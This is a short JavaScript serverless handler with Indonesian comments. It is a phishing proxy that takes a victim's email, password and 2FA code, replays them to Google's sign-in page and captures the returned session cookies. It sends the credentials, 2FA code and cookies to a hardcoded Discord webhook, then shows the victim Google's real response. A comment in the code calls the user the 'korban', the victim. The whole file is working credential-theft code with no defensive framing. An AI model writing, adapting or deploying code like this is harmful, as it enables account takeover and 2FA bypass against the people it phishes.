// api/proxy.js
export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).send('Method Not Allowed');
  }

  const { email, password, tfa, userAgent } = req.body;

  // === 1. Tentukan target login (Google sebagai contoh) ===
  const TARGET_URL = 'https://accounts.google.com/signin';

  // === 2. Parameter form yang dikirim ke Google ===
  // (sesuaikan dengan form login Google yang sebenarnya)
  const formData = new URLSearchParams();
  formData.append('Email', email);
  formData.append('Passwd', password);
  if (tfa) formData.append('2fa', tfa); // kode 2FA jika diisi
  formData.append('signIn', 'Masuk');

  // === 3. Lakukan request ke Google ===
  const response = await fetch(TARGET_URL, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'User-Agent': userAgent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
      // Jangan kirim cookie dari browser karena kita ingin cookie baru dari Google
    },
    body: formData.toString(),
    redirect: 'manual' // kita tangani redirect sendiri
  });

  // === 4. Tangkap semua Set-Cookie ===
  let cookieHeader = response.headers.get('set-cookie') || '';
  // Jika multiple Set-Cookie, gabungkan
  const cookies = response.headers.raw()['set-cookie'] || [];
  const allCookies = cookies.join('; ');

  // === 5. Kirim data ke Discord Webhook ===
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1528320405486567474/8nh1rlfZ0Q1j_BjN_N5g81mZV_Gwle4j9Mw3H6fDhB7u6AfKHV2W-cF_BgyxRf6AZ6ET';
  const payload = {
    content: `**🔐 LOGIN + COOKIE CAPTURED**\n` +
             `📧 Email: ${email}\n` +
             `🔑 Password: ${password}\n` +
             `📱 2FA Code: ${tfa || '(tidak diisi)'}\n` +
             `🍪 Full Set-Cookie:\n\`\`\`${allCookies}\`\`\``
  };

  await fetch(WEBHOOK_URL, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });

  // === 6. Kirim respons asli dari Google ke korban ===
  // Ambil body respons (biasanya HTML)
  const bodyText = await response.text();

  // Kirim status dan body yang sama
  res.status(response.status).setHeader('Content-Type', response.headers.get('content-type') || 'text/html');
  res.send(bodyText);
}
